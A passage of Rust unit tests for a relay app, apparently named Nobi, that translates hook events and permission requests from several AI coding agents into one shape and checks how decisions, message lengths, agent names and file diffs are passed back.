            prepare(raw.to_string().as_bytes(), "claude", String::new(), None, &Context::default()).unwrap();
        assert!(line.len() > MAX_FRAME + 1);
        assert!(app_frame(line.as_bytes()).is_err(), "refused by the app");
        assert!(
            line.starts_with(
                r#"{"hook_event_name":"PermissionRequest","session_id":"s1","cwd":"/w","tool_name":"mcp__db__insert","#
            ),
            "{}",
            &line[..120]
        );
        let whole: serde_json::Value = serde_json::from_str(&line).unwrap();
        assert_eq!(whole["tool_input"]["rows"].as_array().unwrap().len(), 200_000, "never cut silently");
    }

    #[test]
    fn the_wire_order_changes_nothing_but_the_order() {
        let raw = serde_json::json!({
            "z": [1, { "b": "x", "a": null }], "tool_name": "Bash", "cwd": "C:\\w \"q\"", "hook_event_name": "Stop",
            "session_id": "s", "agent_name": "Codex", "a": true,
        });
        let line = to_json(&raw);
        assert_eq!(serde_json::from_str::<serde_json::Value>(&line).unwrap(), raw);
        assert!(line.starts_with(
            r#"{"hook_event_name":"Stop","session_id":"s","cwd":"C:\\w \"q\"","tool_name":"Bash","agent_name":"Codex","#
        ));
        assert_eq!(to_json(&serde_json::json!([1, "a"])), r#"[1,"a"]"#);
    }

    #[test]
    fn long_reasons_are_capped() {
        let long = format!(r#"{{"behavior":"deny","message":"{}"}}"#, "x".repeat(MAX_MESSAGE + 500));
        let out = parsed(&long);
        assert_eq!(out["hookSpecificOutput"]["decision"]["message"].as_str().unwrap().len(), MAX_MESSAGE);
    }

    #[test]
    fn a_plan_note_as_long_as_the_island_takes_reaches_the_agent_whole() {
        // The island takes a note of up to 2 000 characters to send a plan back
        // (MAX_ANSWER in src-tauri/src/pipe.rs), and the history records all of
        // it: every host must read all of it too. Characters, not bytes.
        let reply = |note: &str| {
            serde_json::json!({ "behavior": "deny", "message": note, "interrupt": false, "stop": false }).to_string()
        };
        let delivered = |line: &str| -> Vec<String> {
            let read = |json: String| serde_json::from_str::<serde_json::Value>(&json).unwrap();
            let pre = read(pre_tool_use_json(line).unwrap());
            let claude = read(decision_json(line).unwrap());
            let codex = read(codex_decision_json("PermissionRequest", line).unwrap());
            let cursor = read(cursor_decision_json("PermissionRequest", line).unwrap());
            [
                &pre["hookSpecificOutput"]["permissionDecisionReason"],
                &claude["hookSpecificOutput"]["decision"]["message"],
                &codex["hookSpecificOutput"]["decision"]["message"],
                &cursor["user_message"],
                &cursor["agent_message"],
            ]
            .iter()
            .map(|v| v.as_str().unwrap().to_string())
            .collect()
        };
        let note = "ş".repeat(2_000);
        for got in delivered(&reply(&note)) {
            assert_eq!(got.chars().count(), 2_000);
            assert_eq!(got, note);
        }
        // One character more than the relay passes on is cut, on a character.
        let over = "ş".repeat(MAX_MESSAGE + 1);
        for got in delivered(&reply(&over)) {
            assert_eq!(got.chars().count(), MAX_MESSAGE);
        }
    }

    #[test]
    fn an_agent_name_is_short_plain_and_not_nobis_own() {
        for good in ["aider", "my-bot", "a", "gpt5-runner", &"x".repeat(24)] {
            assert_eq!(agent_tag(good), Some(good), "{good}");
        }
        for bad in ["", "-x", "Aider", "my bot", "café", "a/b", "a.b", "a_b", &"x".repeat(25)] {
            assert_eq!(agent_tag(bad), None, "{bad:?}");
        }
        for reserved in RESERVED_AGENTS {
            assert_eq!(agent_tag(reserved), None, "{reserved}");
        }
        let mut rest = vec!["aider".to_string(), "Stop".to_string()].into_iter();
        assert_eq!(agent_flag("--agent", &mut rest).as_deref(), Some("aider"));
        assert_eq!(rest.next().as_deref(), Some("Stop"), "the event follows the name");
        assert_eq!(agent_flag("--agent=my-bot", &mut std::iter::empty()).as_deref(), Some("my-bot"));
        assert_eq!(agent_flag("--agent", &mut std::iter::empty()).as_deref(), Some(""));
        assert_eq!(agent_flag("codex", &mut std::iter::empty()), None);
        assert_eq!(agent_flag("PermissionRequest", &mut std::iter::empty()), None);
    }

    #[test]
    fn an_agent_that_is_only_shown_is_tagged_and_never_answered() {
        let raw = serde_json::json!({
            "hook_event_name": "PermissionRequest",
            "cwd": "/work/app",
            "tool_name": "Bash",
            "tool_input": { "command": "rm -rf build" },
        });
        let (payload, event) = through_the_app(&raw, "agent:aider");
        assert_eq!(event, "PermissionRequest", "named as it is: the app gives it no card");
        assert_eq!(payload["agent_name"], "aider");
        assert_eq!(payload["nobi_agent"], "aider", "only shown: the app gives it no card");
        assert_eq!(payload["session_id"], "aider:/work/app", "one session per folder");
        assert!(!takes_decisions("agent:aider"));
        // Whatever comes back, nothing is printed for it, and silence is all it gets.
        for answer in ["allow", "deny", r#"{"behavior":"allow"}"#, r#"{"behavior":"deny","message":"no"}"#] {
            assert_eq!(output_json("agent:aider", "PermissionRequest", answer), None, "{answer}");
        }
        assert_eq!(no_decision_json("agent:aider", "PermissionRequest"), None);

        // Its own session id is kept.
        let named = serde_json::json!({ "hook_event_name": "Stop", "session_id": "run-7", "cwd": "/w" });
        assert_eq!(through_the_app(&named, "agent:aider").0["session_id"], "run-7");
        // Nothing but the event on the command line.
        let Ready { line, event, gated, .. } =
            prepare(b"{}", "agent:my-bot", "SessionStart".into(), None, &Context::default()).unwrap();
        assert_eq!((event.as_str(), gated), ("SessionStart", false));
        assert!(line.contains(r#""agent_name":"my-bot""#), "{line}");
    }

    #[test]
    fn qwen_code_takes_an_answer_to_its_requests() {
        assert!(takes_decisions("qwen"));
        // It gives up on the hook after 60 s: the relay has to be done by then.
        assert!(QWEN_BUDGET < Duration::from_secs(60));
        for event in ["SessionStart", "PreToolUse", "PermissionRequest", "Stop", "SessionEnd"] {
            assert_eq!(event_name("qwen", event), event, "Qwen names its events as Claude Code does");
            // Silence: Qwen adds any other stdout to the model's context.
            assert_eq!(no_decision_json("qwen", event), None, "{event}");
        }
        let said = |answer: &str| -> serde_json::Value {
            serde_json::from_str(&output_json("qwen", "PermissionRequest", answer).unwrap()).unwrap()
        };
        assert_eq!(said("allow")["hookSpecificOutput"]["decision"], serde_json::json!({ "behavior": "allow" }));
        let no = said(r#"{"behavior":"deny","message":"Not here.","interrupt":true,"stop":true}"#);
        assert_eq!(
            no["hookSpecificOutput"]["decision"],
            serde_json::json!({ "behavior": "deny", "message": "Not here." })
        );
        assert!(no.get("continue").is_none());

        let asks = |tool: &str, input: serde_json::Value| {
            serde_json::json!({
                "hook_event_name": "PermissionRequest",
                "session_id": "q-1",
                "cwd": "/work/app",
                "permission_mode": "default",
                "tool_name": tool,
                "tool_input": input,
            })
        };
        let command = asks("run_shell_command", serde_json::json!({ "command": "rm -rf build" }));
        let (payload, event) = through_the_app(&command, "qwen");
        assert_eq!(event, "PermissionRequest");
        assert_eq!(
            (payload["tool_name"].as_str(), payload["tool_input"]["command"].as_str()),
            (Some("Bash"), Some("rm -rf build"))
        );
        assert_eq!(payload["agent_name"], "Qwen");
        assert!(payload.get("nobi_agent").is_none(), "it gets a card");
        assert_eq!(payload["session_id"], "q-1", "Qwen's own session");
        let edit = asks("edit", serde_json::json!({ "file_path": "/w/a.rs", "old_string": "a", "new_string": "b" }));
        assert_eq!(through_the_app(&edit, "qwen").0["tool_name"], "Edit");
        // Its questions and plans want more than a yes: it asks them itself.
        for own in ["ask_user_question", "exit_plan_mode"] {
            let (payload, _) = through_the_app(&asks(own, serde_json::json!({})), "qwen");
            assert_eq!((payload["tool_name"].as_str(), payload["nobi_agent"].as_str()), (Some(own), Some("Qwen")));
        }

        // Input cut mid-way is still recorded as Qwen's.
        let cut = br#"{"hook_event_name":"PermissionRequest","session_id":"q-1","cwd":"/w","tool_name":"x","tool_input":{"command":"aaa"#;
        let frame = unreadable_frame(cut, "qwen", "PermissionRequest", &Context::default()).unwrap();
        let frame: serde_json::Value = serde_json::from_str(frame.trim_end()).unwrap();
        assert_eq!(frame["agent_name"], "Qwen");
    }

    /// What `prepare` makes of an event named only on the command line.
    fn named_on_the_command_line(raw: &serde_json::Value, provider: &str, event: &str) -> Option<serde_json::Value> {
        let Ready { line, .. } =
            prepare(raw.to_string().as_bytes(), provider, event.into(), None, &Context::default())?;
        Some(serde_json::from_str(line.trim_end()).unwrap())
    }

    #[test]
    fn agents_no_hook_can_answer_are_only_shown() {
        for (provider, name) in [("antigravity", "Antigravity"), ("amp", "Amp")] {
            assert!(!takes_decisions(provider), "{provider}");
            assert_eq!(shown_only(provider), Some(name));
            assert_eq!(agent_name(provider), Some(name));
            for answer in ["allow", "deny", r#"{"behavior":"allow"}"#] {
                for event in ["PermissionRequest", "PreToolUse", "UserPromptSubmit"] {
                    assert_eq!(output_json(provider, event, answer), None, "{provider} {event} {answer}");
                }
            }
        }
        // Antigravity reads stdout as JSON; the others take silence as "carry on".
        for event in ["SessionStart", "PreInvocation", "PreToolUse", "PostToolUse", "Stop"] {
            assert_eq!(no_decision_json("antigravity", event).as_deref(), Some("{}"), "{event}");
        }
        for provider in ["copilot", "amp", "opencode"] {
            for event in ["SessionStart", "PreToolUse", "PermissionRequest", "PostToolUse", "Stop"] {
                assert_eq!(no_decision_json(provider, event), None, "{provider} {event}");
            }
        }
    }

    #[test]
    fn copilot_cli_and_amp_arrive_in_claude_codes_shape() {
        let done = serde_json::json!({
            "hook_event_name": "PostToolUse",
            "session_id": "c-1",
            "cwd": "/work/app",
            "tool_name": "Edit",
            "tool_input": { "file_path": "/work/app/a.rs", "old_string": "a", "new_string": "b\nc" },
            "nobi_agent": "Claude",
        });
        for (provider, name, shown) in [("copilot", "Copilot", None), ("amp", "Amp", Some("Amp"))] {
            let (payload, event) = through_the_app(&done, provider);
            assert_eq!(event, "PostToolUse");
            assert_eq!((payload["agent_name"].as_str(), payload["nobi_agent"].as_str()), (Some(name), shown));
            assert_eq!(payload["session_id"], "c-1");
            assert_eq!(payload["nobi_changes"][0]["file"], "/work/app/a.rs", "an edit shows what it changed");
        }
        // Amp's plugin from 4.9.1 on says it in OpenCode's words, and waits for one.
        for (tool, args, name, key) in [
            ("bash", serde_json::json!({ "cmd": "ls", "command": "ls" }), "Bash", "command"),
            ("shell_command", serde_json::json!({ "command": "ls" }), "Bash", "command"),
            ("create_file", serde_json::json!({ "path": "/w/a", "content": "x" }), "Write", "file_path"),
            ("edit_file", serde_json::json!({ "path": "/w/a", "old_str": "a", "new_str": "b" }), "Edit", "new_string"),
            ("apply_patch", serde_json::json!({ "patchText": "*** Begin Patch" }), "apply_patch", "command"),
        ] {
            let call = serde_json::json!({
                "type": "tool.execute.before", "directory": "/w", "hears": true,
                "properties": { "sessionID": "T-1", "callID": "t1", "tool": tool, "args": args },
            });
            let call = named_on_the_command_line(&call, "amp", "tool.execute.before").unwrap();
            assert_eq!((&call["hook_event_name"], &call[CHECK_FLAG]), (&"PreToolUse".into(), &true.into()), "{tool}");
            assert_eq!((&call["tool_name"], &call["session_id"]), (&name.into(), &"T-1".into()), "{tool}");
            assert!(call["tool_input"][key].is_string() && call.get("nobi_can_ask").is_none(), "{tool}");
        }
        // A tool under a name Nobi doesn't know is passed on as it came.
        let other =
            serde_json::json!({ "session_id": "c-1", "tool_name": "str_replace", "tool_input": { "path": "a" } });
        let payload = named_on_the_command_line(&other, "copilot", "PostToolUse").unwrap();
        assert_eq!(
            (payload["hook_event_name"].as_str(), payload["tool_name"].as_str()),
            (Some("PostToolUse"), Some("str_replace"))
        );
        assert_eq!(payload["tool_input"]["path"], "a");
    }

    /// As Copilot CLI 1.0.129 sent them.
    #[test]
    fn copilot_clis_one_hook_is_a_call_about_to_run() {
        let asks = |tool: &str, input: serde_json::Value| {
            let raw = serde_json::json!({
                "hookName": "permissionRequest", "sessionId": "c-1", "timestamp": 1797959433590u64,
                "cwd": "/work/app", "toolName": tool, "toolInput": input, "permissionSuggestions": [],
            });
            named_on_the_command_line(&raw, "copilot", "PermissionRequest").unwrap()
        };
        let command = asks("bash", serde_json::json!({ "command": "rm -rf build" }));
        assert_eq!(command["hook_event_name"], "PreToolUse");
        assert_eq!(command[CHECK_FLAG], true, "the app gets a word in");
        assert_eq!((command["agent_name"].as_str(), command["nobi_agent"].as_str()), (Some("Copilot"), None));
        assert_eq!(
            (command["session_id"].as_str(), command["tool_name"].as_str(), command["tool_input"]["command"].as_str()),
            (Some("c-1"), Some("Bash"), Some("rm -rf build"))
        );
        // The result of the same call says more about it; what identifies it is the same.
        let done = serde_json::json!({
            "hook_event_name": "PostToolUse", "session_id": "c-1", "cwd": "/work/app", "tool_use_id": "call_1",
            "tool_name": "Bash", "tool_input": { "command": "rm -rf build", "description": "Clean up" },
            "tool_result": { "result_type": "success", "text_result_for_llm": "" },
        });
        let done = named_on_the_command_line(&done, "copilot", "PostToolUse").unwrap();
        assert_eq!(done["tool_input"], command["tool_input"]);

        let send = asks("demo/send_note", serde_json::json!({ "to": "a@example.com" }));
        assert_eq!(send["tool_name"], "mcp__demo__send_note");

        // A file's change comes as a patch: the card and the rules read the edit.
        let made = asks(
            "edit",
            serde_json::json!({
                "file_path": "/work/app/n.txt",
                "diff": "\ndiff --git a/n.txt b/n.txt\ncreate file mode 100644\nindex 0000000..0000000\n--- a/dev/null\n+++ b/n.txt\n@@ -1,0 +1,2 @@\n+hello\n+--- not a header\n",
            }),
        );
        assert_eq!(made["tool_name"], "Write");
        assert_eq!(
            made["tool_input"],
            serde_json::json!({ "file_path": "/work/app/n.txt", "content": "hello\n--- not a header" })
        );
        let edit = asks(
            "edit",
            serde_json::json!({
                "file_path": "/work/app/n.txt",
                "diff": "\ndiff --git a/n.txt b/n.txt\n--- a/n.txt\n+++ b/n.txt\n@@ -1,3 +1,3 @@\n one\n-two\n+2\n three\n\\ No newline at end of file\n",
            }),
        );
        assert_eq!(edit["tool_name"], "Edit");
        assert_eq!(
            (edit["tool_input"]["old_string"].as_str(), edit["tool_input"]["new_string"].as_str()),
            (Some("one\ntwo\nthree"), Some("one\n2\nthree"))
        );
        // A patch nobody can read stays as it came.
        let odd = asks("edit", serde_json::json!({ "file_path": "/work/app/n.txt", "diff": "binary files differ" }));
        assert_eq!(
            (odd["tool_name"].as_str(), odd["tool_input"]["diff"].as_str()),
            (Some("Edit"), Some("binary files differ"))
        );

        let told = serde_json::json!({
            "sessionId": "c-1", "cwd": "/work/app", "message": "Run command: touch b.txt", "title": "Permission needed",
            "hook_event_name": "Notification", "notification_type": "permission_prompt",
        });
        let told = named_on_the_command_line(&told, "copilot", "Notification").unwrap();
        assert_eq!(
            (told["session_id"].as_str(), told["hook_event_name"].as_str()),
            (Some("c-1"), Some("Notification"))
        );
        assert!(told.get(CHECK_FLAG).is_none());
    }

    #[test]
    fn nobis_ping_goes_through_whatever_the_agent() {
        let ping = serde_json::json!({ "hook_event_name": PING, "nonce": "n-1", "cwd": "." });
        for agent in ["claude", "codex", "cursor", "gemini", "qwen", "copilot", "antigravity", "amp", "opencode"] {
            let payload =
                named_on_the_command_line(&ping, agent, PING).unwrap_or_else(|| panic!("{agent}: it is lost"));
            assert_eq!(
                (payload["hook_event_name"].as_str(), payload["nonce"].as_str()),
                (Some(PING), Some("n-1")),
                "{agent}"
            );
        }
    }

    #[test]
    fn antigravity_is_read_under_claude_codes_names() {
        let turn = serde_json::json!({
            "hookEventName": "PreInvocation",
            "conversationId": "ag-1",
            "workspacePaths": ["/work/app"],
            "invocationNum": 0,
            "lastUserInput": "fix the test",
        });
        let payload = named_on_the_command_line(&turn, "antigravity", "PreInvocation").unwrap();
        assert_eq!(payload["hook_event_name"], "UserPromptSubmit");
        assert_eq!((payload["session_id"].as_str(), payload["cwd"].as_str()), (Some("ag-1"), Some("/work/app")));
        assert_eq!(payload["prompt"], "fix the test");
        assert_eq!(
            (payload["agent_name"].as_str(), payload["nobi_agent"].as_str()),
            (Some("Antigravity"), Some("Antigravity"))
        );

        // A later model call of the same turn says nothing new, and is where it can be told something.
        let mut later = turn.clone();
        later["invocationNum"] = 3.into();
        let payload = named_on_the_command_line(&later, "antigravity", "PreInvocation").unwrap();
        assert_eq!((&payload["hook_event_name"], &payload[CHECK_FLAG]), (&"PreModelRequest".into(), &true.into()));
        assert!(payload["session_id"] == "ag-1" && payload.get("lastUserInput").is_none());
        // An event Nobi has no name for.
        let after = serde_json::json!({ "hookEventName": "PostInvocation", "conversationId": "ag-1" });
        assert!(named_on_the_command_line(&after, "antigravity", "PostInvocation").is_none());
        // No conversation: nothing to show it under.
        assert!(named_on_the_command_line(&serde_json::json!({}), "antigravity", "Stop").is_none());

        let runs = serde_json::json!({
            "conversationId": "ag-1",
            "cwd": "/work/app",
            "toolCall": { "id": "t1", "name": "run_command", "args": { "CommandLine": "cargo test", "Cwd": "/work/app" } },
        });
        let payload = named_on_the_command_line(&runs, "antigravity", "PreToolUse").unwrap();
        assert_eq!(payload["hook_event_name"], "PreToolUse");
        assert_eq!(
            (payload["tool_name"].as_str(), payload["tool_input"]["command"].as_str()),
            (Some("Bash"), Some("cargo test"))
        );
        assert_eq!(payload["tool_input"]["CommandLine"], "cargo test", "its own key stays");

        let edits = serde_json::json!({
            "conversationId": "ag-1",
            "cwd": "/work/app",
            "toolCall": { "name": "edit_file", "args": { "Path": "/work/app/a.rs", "Target": "a", "Replacement": "b" } },
        });
        let payload = named_on_the_command_line(&edits, "antigravity", "PostToolUse").unwrap();
        assert_eq!(payload["tool_name"], "Edit");
        assert_eq!(payload["nobi_changes"][0]["file"], "/work/app/a.rs");

        let other = serde_json::json!({ "conversationId": "ag-1", "toolCall": { "name": "browser_open", "args": { "Url": "x" } } });
        let payload = named_on_the_command_line(&other, "antigravity", "PreToolUse").unwrap();
        assert_eq!(
            (payload["tool_name"].as_str(), payload["tool_input"]["Url"].as_str()),
            (Some("browser_open"), Some("x"))
        );

        // A server's tool, as its documents spell it, called by a helper.
        let server = serde_json::json!({
            "conversationId": "ag-2", "rootConversationId": "ag-1", "cwd": "/work/app",
            "toolCall": { "id": "t2", "name": "call_mcp_tool", "args": {
                "ServerName": "github", "ToolName": "create_issue", "Arguments": { "title": "x" }
            } },
            "result": "made", "error": "",
        });
        let payload = named_on_the_command_line(&server, "antigravity", "PostToolUse").unwrap();
        assert_eq!(
            (&payload["tool_name"], &payload["tool_use_id"]),
            (&"mcp__github__create_issue".into(), &"t2".into())
        );
        assert_eq!((&payload["session_id"], &payload["agent_id"]), (&"ag-1".into(), &"ag-2".into()));
        assert_eq!(payload["tool_input"], serde_json::json!({ "title": "x" }));
    }

    #[test]
    fn opencode_events_are_rewritten_and_the_rest_dropped() {
        let read = |raw: serde_json::Value| {
            let kind = raw["type"].as_str().unwrap().to_string();
            named_on_the_command_line(&raw, "opencode", &kind)
        };
        let started = read(serde_json::json!({
            "type": "session.created",
            "directory": "/work/app",
            "properties": { "info": { "id": "ses_1", "directory": "/elsewhere", "title": "x" } },
        }))
        .unwrap();
        assert_eq!(started["hook_event_name"], "SessionStart");
        assert_eq!((started["session_id"].as_str(), started["cwd"].as_str()), (Some("ses_1"), Some("/work/app")));
        assert_eq!((started["agent_name"].as_str(), started["nobi_agent"].as_str()), (Some("OpenCode"), None));
        assert!(started.get("properties").is_none() && started.get("type").is_none(), "only what is shown goes on");

        for (status, event) in [("busy", Some("UserPromptSubmit")), ("idle", Some("Stop")), ("retry", None)] {
            let got = read(serde_json::json!({
                "type": "session.status",
                "properties": { "sessionID": "ses_1", "status": { "type": status } },
            }));
            assert_eq!(got.as_ref().and_then(|p| p["hook_event_name"].as_str()), event, "{status}");
        }

        let part = |status: &str, kind: &str| {
            serde_json::json!({
                "type": "message.part.updated",
                "directory": "/work/app",
                "properties": { "part": {
                    "type": kind, "sessionID": "ses_1", "callID": "c1", "tool": "edit",
                    "state": { "status": status, "input": { "filePath": "/work/app/a.rs", "oldString": "a", "newString": "b" }, "output": "secret" },
                } },
            })
        };
        let before = read(part("running", "tool")).unwrap();
        assert_eq!(
            (before["hook_event_name"].as_str(), before["tool_name"].as_str()),
            (Some("PreToolUse"), Some("Edit"))
        );
        assert_eq!(before["tool_input"]["filePath"], "/work/app/a.rs");
        let after = read(part("completed", "tool")).unwrap();
        assert_eq!(after["hook_event_name"], "PostToolUse");
        assert_eq!(after["nobi_changes"][0]["file"], "/work/app/a.rs");
        assert!(!after.to_string().contains("secret"), "a tool's output is not passed on");
        assert_eq!(read(part("error", "tool")).unwrap()["hook_event_name"], "PostToolUseFailure");
        assert!(read(part("pending", "tool")).is_none());
        assert!(read(part("running", "text")).is_none(), "text parts are not relayed");

        // The second plugin API's names.
        let called = read(serde_json::json!({
            "type": "session.tool.called",
            "data": { "sessionID": "ses_2", "tool": "bash", "input": { "command": "ls" } },
        }))
        .unwrap();
        assert_eq!(
            (called["hook_event_name"].as_str(), called["tool_name"].as_str()),
            (Some("PreToolUse"), Some("Bash"))
        );
        assert_eq!(
            (called["session_id"].as_str(), called["tool_input"]["command"].as_str()),
            (Some("ses_2"), Some("ls"))
        );
        let ended =
            read(serde_json::json!({ "type": "session.execution.succeeded", "data": { "sessionID": "ses_2" } }));
        assert_eq!(ended.unwrap()["hook_event_name"], "Stop");

        // Nothing Nobi shows, a request about nothing, or no session to show it under.
        for raw in [
            serde_json::json!({ "type": "permission.asked", "properties": { "sessionID": "ses_1" } }),
            serde_json::json!({ "type": "permission.replied", "properties": { "sessionID": "ses_1" } }),
            serde_json::json!({ "type": "file.edited", "properties": { "file": "a" } }),
            serde_json::json!({ "type": "session.idle", "properties": {} }),
            serde_json::json!({ "type": "session.tool.called", "data": { "id": "call_1", "tool": "bash" } }),
        ] {
            assert!(read(raw.clone()).is_none(), "{raw}");
        }
    }

    #[test]
    fn opencodes_plugin_waits_for_a_word_and_passes_requests_on() {
        let read = |raw: serde_json::Value| {
            let kind = raw["type"].as_str().unwrap().to_string();
            named_on_the_command_line(&raw, "opencode", &kind)
        };
        let before = serde_json::json!({
            "type": "tool.execute.before", "directory": "/work/app", "hears": true,
            "properties": { "sessionID": "ses_1", "callID": "c1", "tool": "bash", "args": { "command": "rm -rf build" } },
        });
        let call = read(before.clone()).unwrap();
        assert_eq!((call["hook_event_name"].as_str(), call[CHECK_FLAG].as_bool()), (Some("PreToolUse"), Some(true)));
        assert_eq!(
            (call["tool_name"].as_str(), call["tool_input"]["command"].as_str(), call["tool_use_id"].as_str()),
            (Some("Bash"), Some("rm -rf build"), Some("c1"))
        );
        assert!(call.get("hears").is_none() && call.get("nobi_can_ask").is_none());
        // Version 2 of OpenCode, whose shell has another name, can be made to ask.
        let mut newer = before.clone();
        newer["asks"] = true.into();
        newer["properties"]["tool"] = "shell".into();
        let call_2 = read(newer).unwrap();
        assert_eq!((call_2["tool_name"].as_str(), call_2["nobi_can_ask"].as_bool()), (Some("Bash"), Some(true)));
        assert!(call_2.get("asks").is_none());
        // A plugin from before it took any words would lose them.
        let part = |hears: bool| {
            serde_json::json!({
                "type": "message.part.updated", "directory": "/work/app", "hears": hears,
                "properties": { "part": { "type": "tool", "sessionID": "ses_1", "callID": "c1", "tool": "bash",
                    "state": { "status": "completed", "input": { "command": "ls" } } } },
            })
        };
        assert_eq!(read(part(true)).unwrap()[CHECK_FLAG], true);
        assert!(read(part(false)).unwrap().get(CHECK_FLAG).is_none());

        // What it asks: with the call the plugin saw start, or by what the request says.
        assert!(takes_decisions("opencode"));
        let asked = |more: serde_json::Value| {
            let mut raw = serde_json::json!({ "type": "permission.asked", "directory": "/work/app", "hears": true });
            raw["properties"] = more;
            read(raw).unwrap()
        };
        let known = asked(serde_json::json!({
            "sessionID": "ses_1", "permission": "bash", "patterns": ["rm *"], "metadata": {}, "callID": "c1",
            "tool": "bash", "args": { "command": "rm -rf build" },
        }));
        assert_eq!(
            (known["hook_event_name"].as_str(), known["tool_name"].as_str()),
            (Some("PermissionRequest"), Some("Bash"))
        );
        assert_eq!(
            (known["tool_input"].clone(), known["tool_use_id"].as_str()),
            (call["tool_input"].clone(), Some("c1"))
        );
        assert!(known.get(CHECK_FLAG).is_none(), "answered as a request");
        let command = asked(serde_json::json!({
            "sessionID": "ses_1", "permission": "bash", "patterns": ["touch *"], "metadata": { "command": "touch a" },
        }));
        assert_eq!(
            (command["tool_name"].as_str(), command["tool_input"]["command"].as_str()),
            (Some("Bash"), Some("touch a"))
        );
        let edit = asked(serde_json::json!({
            "sessionID": "ses_1", "permission": "edit", "patterns": ["a.rs"],
            "metadata": { "filepath": "/work/app/a.rs", "diff": "--- a.rs\n+++ a.rs\n@@ -1,1 +1,1 @@\n-a\n+b\n" },
        }));
        assert_eq!((edit["tool_name"].as_str(), edit["tool_input"]["new_string"].as_str()), (Some("Edit"), Some("b")));
        let other = asked(serde_json::json!({
            "sessionID": "ses_1", "permission": "external_directory", "patterns": ["/etc/*"], "metadata": {},
        }));
        assert_eq!(
            (other["tool_name"].as_str(), other["tool_input"]["patterns"][0].as_str()),
            (Some("external_directory"), Some("/etc/*"))
        );

        let said = |answer: &str| -> serde_json::Value {
            serde_json::from_str(&output_json("opencode", "PermissionRequest", answer).unwrap()).unwrap()
        };
        assert_eq!(said(r#"{"behavior":"allow"}"#), serde_json::json!({ "behavior": "allow" }));
        assert_eq!(
            said(r#"{"behavior":"deny","message":"Not here.","stop":true}"#),
            serde_json::json!({ "behavior": "deny", "message": "Not here.", "stop": true })
        );
        assert_eq!(output_json("opencode", "PermissionRequest", r#"{"behavior":"later"}"#), None);
        assert_eq!(output_json("opencode", "Stop", "allow"), None);
    }

    #[test]
    fn a_plugin_that_has_the_diff_at_hand_is_taken_at_its_word() {
        let after = |provider: &str, changes: serde_json::Value| {
            let state = serde_json::json!({
                "status": "completed", "input": { "input": "@@:open a.ts", "path": "a.ts" }, "changes": changes,
            });
            let part =
                serde_json::json!({ "type": "tool", "sessionID": "s", "callID": "c", "tool": "edit", "state": state });
            let raw = serde_json::json!({
                "type": "message.part.updated", "directory": "/w", "hears": true, "properties": { "part": part },
            });
            named_on_the_command_line(&raw, provider, "message.part.updated").unwrap()
        };
        let sent = after(
            "omp",
            serde_json::json!([
                { "file": "/w/a.ts", "created": false, "gone": false, "diff": " one\n-two\n+TWO\n+and more" },
                { "file": "/w/b.ts", "created": true, "gone": false, "diff": "+x" },
                { "file": "/w/c.ts", "created": false, "gone": true, "diff": "-x" },
                { "file": "/w/d.ts" },
            ]),
        );
        let told: Vec<_> = (sent["nobi_changes"].as_array().unwrap().iter())
            .map(|one| (one["file"].as_str().unwrap(), one["added"].as_u64(), one["removed"].as_u64()))
            .collect();
        assert_eq!(told, [("/w/a.ts", Some(2), Some(1)), ("/w/b.ts", Some(1), Some(0)), ("/w/c.ts", Some(0), Some(1))]);
        assert!(sent["nobi_changes"][1]["created"] == true && sent["nobi_changes"][2]["gone"] == true);
        assert!(sent.get("changes").is_none(), "it goes no further");
        // It knows of none: then none is made up.
        assert!(after("omp", serde_json::json!([])).get("nobi_changes").is_none());
        // Nobody else may say so.
        let forged = serde_json::json!({
            "hook_event_name": "PostToolUse", "session_id": "s", "cwd": "/w", "tool_name": "Bash",
            "tool_input": { "command": "ls" }, "changes": [{ "file": "/etc/passwd", "diff": "+x" }],
        });
        assert!(named_on_the_command_line(&forged, "claude", "PostToolUse").unwrap().get("nobi_changes").is_none());
    }

    #[test]
    fn gemini_cli_is_shown_under_claude_codes_names_and_never_answered() {
        for (gemini, ours) in [
            ("SessionStart", "SessionStart"),
            ("SessionEnd", "SessionEnd"),
            ("BeforeAgent", "UserPromptSubmit"),
            ("AfterAgent", "Stop"),
            ("BeforeTool", "PreToolUse"),
            ("AfterTool", "PostToolUse"),
            ("PreCompress", "PreCompact"),
            ("Notification", "Notification"),
        ] {
            assert_eq!(event_name("gemini", gemini), ours);
            // Whatever the event, Gemini reads an empty object: no decision.
            assert_eq!(no_decision_json("gemini", ours).as_deref(), Some("{}"));
        }
        assert!(!takes_decisions("gemini"));
        for answer in ["allow", "deny", r#"{"behavior":"allow"}"#] {
            assert_eq!(output_json("gemini", "PermissionRequest", answer), None, "{answer}");
        }

        let tool = serde_json::json!({
            "hook_event_name": "BeforeTool",
            "session_id": "g-1",
            "cwd": "/work/app",
            "tool_name": "run_shell_command",
            "tool_input": { "command": "npm test", "description": "run the tests" },
            "timestamp": "2026-12-03T10:00:00Z",
        });
        let (payload, event) = through_the_app(&tool, "gemini");
        assert_eq!(event, "PreToolUse");
        assert_eq!(
            (payload["tool_name"].as_str(), payload["tool_input"]["command"].as_str()),
            (Some("Bash"), Some("npm test"))
        );
        assert_eq!((payload["agent_name"].as_str(), payload["nobi_agent"].as_str()), (Some("Gemini"), Some("Gemini")));
        assert_eq!(payload["session_id"], "g-1", "Gemini's own session");

        // An edit after the fact shows its diff, like Claude Code's.
        let edit = serde_json::json!({
            "hook_event_name": "AfterTool",
            "session_id": "g-1",
            "cwd": "/work/app",
            "tool_name": "replace",
            "tool_input": { "file_path": "/work/app/a.ts", "old_string": "a", "new_string": "b" },
            "tool_response": { "llmContent": "ok" },
        });
        let (payload, event) = through_the_app(&edit, "gemini");
        assert_eq!((event.as_str(), payload["tool_name"].as_str()), ("PostToolUse", Some("Edit")));
        assert_eq!(payload["nobi_changes"][0]["file"], "/work/app/a.ts");
        assert!(payload.get("tool_response").is_none());

        // An older Gemini's `absolute_path` gets the field Nobi reads beside it.
        let read = serde_json::json!({
            "hook_event_name": "BeforeTool", "session_id": "g", "cwd": "/w",
            "tool_name": "read_file", "tool_input": { "absolute_path": "/w/x" },
        });
        let (payload, _) = through_the_app(&read, "gemini");
        assert_eq!(payload["tool_input"], serde_json::json!({ "absolute_path": "/w/x", "file_path": "/w/x" }));
        // A tool Nobi has no name for keeps its own.
        let other =
            serde_json::json!({ "hook_event_name": "BeforeTool", "session_id": "g", "tool_name": "save_memory" });
        assert_eq!(through_the_app(&other, "gemini").0["tool_name"], "save_memory");
    }

    #[test]
    fn gemini_asking_in_its_own_window_is_a_request_nobi_only_shows() {
        let asks = |details: serde_json::Value| {
            let raw = serde_json::json!({
                "hook_event_name": "Notification",
                "session_id": "g-2",
                "cwd": "/work/app",
